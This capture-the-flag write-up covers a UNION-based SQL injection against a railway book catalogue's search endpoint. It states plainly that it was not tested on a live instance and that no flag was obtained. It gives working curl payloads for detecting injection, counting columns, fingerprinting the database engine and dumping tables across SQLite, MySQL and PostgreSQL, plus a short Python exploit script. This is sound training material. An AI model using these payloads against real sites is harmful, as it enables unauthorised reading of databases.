# Catalogue Union — Solution

| | |
|---|---|
| **Category** | Web |
| **Points** | 302 (listed at 250 in the original challenge metadata) |
| **Type** | DynamicContainer (isolated HTTP service, internal port 8080) |
| **Status** | 📝 **Not run against a live instance.** The procedure follows from the briefing. Table and column names must be read from the instance in step 4. |
| **Files** | briefing (the same text ships in `../CATALOUGE UNION FILES/catalogue-union-files/briefing.txt`); helper: `exploit.py` |

## Flag

**Not obtained.** The instance flag has the form `PCC{` + 64 uppercase hex + `}`.

---

## Vulnerability / Concept

**UNION-based SQL injection.** The briefing says:

> A railway book catalogue also stores a sealed dispatch. Recover the dispatch through the search interface.
> `GET /search?q=rail` returns **title and author columns** from the catalogue.

The search term is pasted into a query such as

```sql
SELECT title, author FROM books WHERE title LIKE '%<q>%'
```

If you close the string literal with `'`, you can append `UNION SELECT <2 columns> FROM <any table>`. The extra rows are printed next to the real books, so any table in the database can be read, including the one holding the "sealed dispatch". The two printed columns (`title`, `author`) mean the injected `SELECT` must also have **exactly two columns**.

---

## Step-by-step Procedure

### 0. Reach the instance

```bash
python D:/buraq-ctf/_platform/ctf.py @m21 proxy <ENTRY_ID> 8080
BASE=http://127.0.0.1:8080
```

`curl -G --data-urlencode` handles all URL encoding (quotes, spaces, `%`, `#`), so payloads below are written in plain text.

### 1. Baseline

```bash
curl -s -G $BASE/search --data-urlencode "q=rail"
```

Note how rows are rendered (JSON list, HTML table, …) and how many there are.

### 2. Confirm injection and find the string context

```bash
curl -s -G $BASE/search --data-urlencode "q=rail'"                    # error or empty → quote breaks the query
curl -s -G $BASE/search --data-urlencode "q=rail%' AND (1=1)-- -"     # same rows as baseline  (LIKE '%rail%' context)
curl -s -G $BASE/search --data-urlencode "q=rail%' AND (1=2)-- -"     # no rows
```

The `-- -` comment removes the query's own closing `%'`, so the `%` is added back by hand. If the term is compared with `=` rather than `LIKE`, use `rail' AND (1=1)-- -`. If `'` changes nothing, try `"` in place of `'`, or a numeric context (`rail OR 1=1`).

### 3. Confirm the column count (expect 2)

```bash
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT 'A','B'-- -"
curl -s -G $BASE/search --data-urlencode "q=zzz' ORDER BY 3-- -"     # should error → only 2 columns
```

`zzz` matches no books, so only the injected row (`A`, `B`) comes back. If `-- -` is not accepted as a comment, let the query's own closing quote finish your payload:
`zzz' UNION SELECT 'A','B' WHERE '1' LIKE '1`. This becomes `... WHERE '1' LIKE '1%'` in a `LIKE '%<q>%'` query and `... WHERE '1' LIKE '1'` in a `= '<q>'` query, and both are true.

### 4. Fingerprint the DBMS and list tables

Try in order; the first one that returns a row tells you the engine:

```bash
# SQLite
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT sqlite_version(),'sqlite'-- -"
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT name, sql FROM sqlite_master WHERE type='table'-- -"

# MySQL / MariaDB
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT @@version,'mysql'-- -"
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT table_name, column_name FROM information_schema.columns WHERE table_schema=database()-- -"

# PostgreSQL
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT version(),'pg'-- -"
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT table_name, column_name FROM information_schema.columns WHERE table_schema='public'-- -"
```

On SQLite the `sql` column holds each `CREATE TABLE` statement, so one request gives every table **and** its columns. Look for a table that is not the book catalogue, e.g. `dispatch`, `dispatches`, `sealed_dispatch`, `receipts`, `secrets`.

### 5. Dump the sealed dispatch

Substitute the real names from step 4:

```bash
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT <column>, 'x' FROM <dispatch_table>-- -"
# If the row has several columns, concatenate them into one output column:
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT <col1> || ':' || <col2>, 'x' FROM <dispatch_table>-- -"   # SQLite/Postgres
curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT CONCAT(<col1>,':',<col2>), 'x' FROM <dispatch_table>-- -" # MySQL
```

If the column types matter (Postgres is strict), cast: `CAST(<col> AS TEXT)`.

---

## Key Insight

The search box is a window onto the **whole database**, not just the catalogue. Because the page already prints two text columns, a `UNION SELECT` with two columns lets you print any row of any table. The "sealed" dispatch is protected only by not being linked from the UI.

---

## Payload / Commands

### Final payload shape

```
GET /search?q=zzz'%20UNION%20SELECT%20<column>,'x'%20FROM%20<dispatch_table>--%20-
```

### Automated (stdlib Python)

```python
import re, sys, urllib.parse, urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080"

def search(q):
    url = BASE + "/search?" + urllib.parse.urlencode({"q": q})
    try:
        return urllib.request.urlopen(url, timeout=10).read().decode()
    except urllib.error.HTTPError as e:
        return f"HTTP {e.code}: {e.read().decode()}"

print(search("zzz' UNION SELECT 'A','B'-- -"))                                  # 2-column check
print(search("zzz' UNION SELECT name, sql FROM sqlite_master WHERE type='table'-- -"))
# after reading the schema:
# out = search("zzz' UNION SELECT <column>,'x' FROM <dispatch_table>-- -")
# print(re.findall(r"PCC\{[0-9A-F]{64}\}", out))
```

`exploit.py` in this folder runs the sqlite_master dump and then guesses common table/column names (`flag`, `dispatch`, `sealed`, `receipt`, …).

---

## Verification

1. **Control:** `q=zzz' UNION SELECT 'A','B'-- -` returns exactly one row (`A`, `B`). This proves the two-column UNION reaches the output.
2. **Schema sanity:** the `sqlite_master` (or `information_schema`) dump shows the books table **plus** an extra table. The dispatch is read from that extra table, not invented.
3. **Flag format:**
   ```bash
   curl -s -G $BASE/search --data-urlencode "q=zzz' UNION SELECT <column>,'x' FROM <dispatch_table>-- -" \
     | grep -oE 'PCC\{[0-9A-F]{64}\}'
   ```
